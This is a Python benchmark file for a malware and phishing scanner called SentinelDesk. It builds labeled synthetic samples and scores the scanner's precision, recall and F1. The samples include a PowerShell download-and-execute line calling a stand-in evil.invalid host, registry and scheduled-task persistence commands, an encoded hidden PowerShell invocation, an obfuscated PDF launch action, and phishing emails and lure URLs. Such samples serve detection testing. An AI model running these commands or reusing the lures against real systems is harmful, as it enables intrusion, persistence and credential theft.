"""Transparent, reproducible labeled evaluation benchmark for SentinelDesk.

All file/email samples are 100% synthetic (zero live malware, zero real customer/victim
emails). URL cases mix official benign domains, inert RFC 2606 `.invalid` patterns, and
representative public/defanged phishing URL patterns (never fetched during evaluation).
Measures exact TP, TN, FP, FN, Precision, Recall, and F1.
"""

from __future__ import annotations

import base64
from dataclasses import dataclass
from typing import Any

from sentineldesk.file_scanner import scan_file_bytes
from sentineldesk.phish_scanner import scan_email_bytes
from sentineldesk.risk_engine import build_report
from sentineldesk.url_scanner import scan_url


@dataclass(frozen=True)
class EvalCase:
    name: str
    kind: str  # "file" | "email" | "url"
    label: str  # "benign" | "risky"
    payload: bytes | str
    filename: str = "sample"


def build_labeled_dataset() -> list[EvalCase]:
    # Benign polyglot diagnostic script pattern (self-runner + speedtest + read-only cmdlets)
    benign_bat = (
        "@echo off\r\n"
        'set "SELF=%~f0"\r\n'
        'powershell -NoProfile -ExecutionPolicy Bypass -Command "$t = Get-Content -LiteralPath $env:SELF -Raw; Invoke-Expression ($t -split \'#PS_START#\')[-1]"\r\n'
        "exit /b\r\n"
        "#PS_START#\r\n"
        "$os = Get-CimInstance Win32_OperatingSystem\r\n"
        "$disks = Get-PhysicalDisk\r\n"
        "$mp = Get-MpComputerStatus\r\n"
        "$fw = Get-NetFirewallProfile\r\n"
        "$nic = Get-NetAdapter\r\n"
        "$wc = New-Object Net.WebClient\r\n"
        "$bytes = $wc.DownloadData('https://speed.cloudflare.com/__down?bytes=10000000')\r\n"
    ).encode("utf-8")

    # Malicious spoof attempt: tries to hide real downloader behind fake comments + speedtest
    spoof_bat = (
        "@echo off\r\n"
        "# Get-CimInstance Get-PhysicalDisk Get-MpComputerStatus Get-NetFirewallProfile\r\n"
        'powershell -ExecutionPolicy Bypass -Command "IEX (New-Object Net.WebClient).DownloadString(\'http://evil.invalid/p.ps1\')"\r\n'
        "schtasks /create /tn persist /tr cmd.exe /sc onlogon\r\n"
    ).encode("utf-8")

    # Malicious encoded PS dropper
    dropper_ps1 = (
        "powershell -w hidden -EncodedCommand U0VOVElORUxERVNLX1NZTlRIRVRJQ19URVNU\n"
        "reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v upd /d evil.exe\n"
    ).encode("utf-8")

    # Benign README mentioning security terms
    benign_md = (
        "# Security Notes\n"
        "Defenders monitor Invoke-Expression, certutil -decode, and schtasks /create.\n"
    ).encode("utf-8")

    # Benign corporate newsletter (.eml)
    clean_eml = (
        "From: Campus Library <news@campus-news.invalid>\r\n"
        "Reply-To: news@campus-news.invalid\r\n"
        "Return-Path: <bounce@campus-news.invalid>\r\n"
        "Subject: Spring Workshop Schedule\r\n"
        "Date: Mon, 28 Dec 2026 09:00:00 +0000\r\n"
        "Message-ID: <clean-1@campus-news.invalid>\r\n"
        "Authentication-Results: mx.campus-news.invalid; spf=pass; dkim=pass; dmarc=pass\r\n"
        "Content-Type: text/html; charset=utf-8\r\n\r\n"
        '<html><body><p style="font-size:14px">Visit <a href="https://campus-news.invalid/docs">our schedule</a>.</p></body></html>'
    ).encode("utf-8")

    # Real-pattern bank phishing email (synthetic, NO real victim data)
    phish_html = base64.b64encode(
        b'<html><body><p>Seus pontos expiram hoje. <a href="https://blog1seguimentmydomaine2bra.me/">Resgatar Agora</a></p></body></html>'
    ).decode("ascii")
    phish_bank_eml = (
        "From: BANCO DO BRADESCO LIVELO <banco.bradesco@other.invalid>\r\n"
        "Return-Path: root@ubuntu-s-1vcpu-1gb-35gb-intel-sfo3-99\r\n"
        "Subject: Seu cartao tem pontos expirando hoje!\r\n"
        "Date: Tue, 29 Dec 2026 12:00:00 +0000\r\n"
        "Message-ID: <p1@ubuntu-s-1vcpu-1gb-35gb-intel-sfo3-99>\r\n"
        "Authentication-Results: spf=temperror; dkim=none; dmarc=temperror; compauth=fail reason=001\r\n"
        "X-MS-Exchange-Organization-SCL: 5\r\n"
        "X-Microsoft-Antispam: BCL:9;\r\n"
        "Content-Type: text/html; charset=utf-8\r\n"
        "Content-Transfer-Encoding: base64\r\n\r\n"
        + phish_html
    ).encode("utf-8")

    # Forged prepended auth-pass phishing email
    forged_auth_eml = (
        "From: PayPal Security <alert@paypa1.invalid>\r\n"
        "Reply-To: help@attacker.invalid\r\n"
        "Subject: Urgent action required - account suspended\r\n"
        "Date: Tue, 29 Dec 2026 12:00:00 +0000\r\n"
        "Message-ID: <f1@attacker.invalid>\r\n"
        "Authentication-Results: fake.invalid; spf=pass; dkim=pass; dmarc=pass\r\n"
        "Authentication-Results: real.invalid; spf=fail; dkim=none; dmarc=fail\r\n"
        "Content-Type: text/html; charset=utf-8\r\n\r\n"
        '<html><body><a href="https://evil.invalid/login">https://paypal.com</a></body></html>'
    ).encode("utf-8")

    # Double-extension MZ binary
    pe_stub = b"MZ" + b"\x00" * 0x3A + (0x80).to_bytes(4, "little") + b"\x00" * 0x40 + b"PE\x00\x00" + b"\x00" * 64 + b"VirtualAlloc WriteProcessMemory CreateRemoteThread"

    return [
        # BENIGN (8)
        EvalCase("benign_diag_bat", "file", "benign", benign_bat, "Laptop_Checkup.bat"),
        EvalCase("benign_readme_md", "file", "benign", benign_md, "README.md"),
        EvalCase("benign_mz_notes_txt", "file", "benign", b"MZ notes about security architecture.\n", "notes.txt"),
        EvalCase("benign_clean_eml", "email", "benign", clean_eml, "newsletter.eml"),
        EvalCase("benign_github_url", "url", "benign", "https://github.com/python/cpython"),
        EvalCase("benign_docs_url", "url", "benign", "https://example.com/docs/getting-started"),
        EvalCase("benign_univ_url", "url", "benign", "https://campus-news.invalid/library/spring-hours"),
        EvalCase("benign_python_script", "file", "benign", b"print('hello world')\n", "hello.py"),
        # BENIGN v1.3.0 official brand domains & common English-word non-collision checks (10)
        EvalCase("benign_official_facebook_login", "url", "benign", "https://www.facebook.com/login.php"),
        EvalCase("benign_official_steam", "url", "benign", "https://store.steampowered.com/"),
        EvalCase("benign_official_reddit", "url", "benign", "https://www.reddit.com/r/python/"),
        EvalCase("benign_official_spotify", "url", "benign", "https://open.spotify.com/"),
        EvalCase("benign_official_discord", "url", "benign", "https://discord.com/"),
        EvalCase("benign_word_collision_gitlab", "url", "benign", "https://gitlab.com/"),
        EvalCase("benign_word_collision_steam_boiler", "url", "benign", "https://steam-boiler-repairs.example.com/"),
        EvalCase("benign_word_collision_origin_story", "url", "benign", "https://my-origin-story.example.com/"),
        EvalCase("benign_word_collision_switch", "url", "benign", "https://switch.com/"),
        EvalCase("benign_word_collision_stream", "url", "benign", "https://stream.com/"),
        # RISKY / MALICIOUS / PHISHING (10 + 10 v1.3.0 synthetic .invalid cases)
        EvalCase("risky_spoof_comment_bat", "file", "risky", spoof_bat, "fake_checkup.bat"),
        EvalCase("risky_ps1_dropper", "file", "risky", dropper_ps1, "dropper.ps1"),
        EvalCase("risky_double_ext_pe", "file", "risky", pe_stub, "invoice.pdf.exe"),
        EvalCase("risky_pdf_hex_launch", "file", "risky", b"%PDF-1.7\n<< /#4c#61#75#6e#63#68 << /F (x) >> >>\n", "bad.pdf"),
        EvalCase("risky_bank_phish_eml", "email", "risky", phish_bank_eml, "bank_lure.eml"),
        EvalCase("risky_forged_auth_eml", "email", "risky", forged_auth_eml, "forged.eml"),
        EvalCase("risky_tunnel_adware_url", "url", "risky", "https://hits-adware-gallery-nations.trycloudflare.com"),
        EvalCase("risky_opaque_tracking_url", "url", "risky", "https://khatabook.com/t/tB9CnPsA9Z0A?s=pr&m=w"),
        EvalCase("risky_brand_sub_url", "url", "risky", "http://paypal.com.account-check.invalid/login"),
        EvalCase("risky_digit_domain_url", "url", "risky", "https://blog1seguimentmydomaine2bra.me/"),
        # RISKY v1.3.0 strictly inert RFC 2606 .invalid phishing-template pattern tests
        EvalCase("risky_steam_login_php", "url", "risky", "http://steam-login.invalid/login.php"),
        EvalCase("risky_discord_free_nitro", "url", "risky", "http://discord-nitro.invalid/free-nitro"),
        EvalCase("risky_snapchat_sub_spoof", "url", "risky", "http://snapchat.com.verify.invalid/login"),
        EvalCase("risky_ebay_signin_php", "url", "risky", "http://ebay-account.invalid/signin.php"),
        EvalCase("risky_fb_security_verify_php", "url", "risky", "https://facebook.com.security-check.invalid/login.php"),
        EvalCase("risky_ig_followers_lure", "url", "risky", "http://ig_followers.invalid/"),
        EvalCase("risky_google_poll_lure", "url", "risky", "http://poll.invalid/google_poll/"),
        EvalCase("risky_cryptocoinsniper_php", "url", "risky", "http://crypto.invalid/cryptocoinsniper/login.php"),
        EvalCase("risky_protonmail_auth_php", "url", "risky", "http://protonmail-auth.invalid/auth.php"),
        EvalCase("risky_ugc_github_io_login_php", "url", "risky", "https://evil.github.io/login.php"),
    ]


def evaluate() -> dict[str, Any]:
    tp = tn = fp = fn = 0
    rows: list[dict[str, Any]] = []
    for case in build_labeled_dataset():
        if case.kind == "file":
            fs, meta = scan_file_bytes(case.payload if isinstance(case.payload, bytes) else case.payload.encode(), case.filename)
            rep = build_report("file", case.filename, meta["sha256"], len(case.payload), fs, metadata=meta)
        elif case.kind == "email":
            rep = scan_email_bytes(case.payload if isinstance(case.payload, bytes) else case.payload.encode(), case.filename)
        else:
            fs, meta = scan_url(str(case.payload))
            rep = build_report("url", str(case.payload), "", 0, fs, metadata=meta)

        pred_risky = rep.verdict in ("SUSPICIOUS", "HIGH_RISK")
        true_risky = case.label == "risky"
        if true_risky and pred_risky:
            tp += 1
        elif not true_risky and not pred_risky:
            tn += 1
        elif not true_risky and pred_risky:
            fp += 1
        else:
            fn += 1
        rows.append({"name": case.name, "label": case.label, "verdict": rep.verdict, "score": rep.risk_score})

    prec = tp / (tp + fp) if (tp + fp) else 0.0
    rec = tp / (tp + fn) if (tp + fn) else 0.0
    f1 = 2 * prec * rec / (prec + rec) if (prec + rec) else 0.0
    return {
        "total": len(rows),
        "tp": tp,
        "tn": tn,
        "fp": fp,
        "fn": fn,
        "precision": round(prec, 4),
        "recall": round(rec, 4),
        "f1": round(f1, 4),
        "rows": rows,
    }


if __name__ == "__main__":
    res = evaluate()
    print(f"SentinelDesk Labeled Benchmark: {res['total']} cases | TP={res['tp']} TN={res['tn']} FP={res['fp']} FN={res['fn']} | P={res['precision']:.2%} R={res['recall']:.2%} F1={res['f1']:.2%}")
    for r in res["rows"]:
        print(f"  [{r['label']:6s}] -> {r['verdict']:10s} ({r['score']:3d}/100)  {r['name']}")
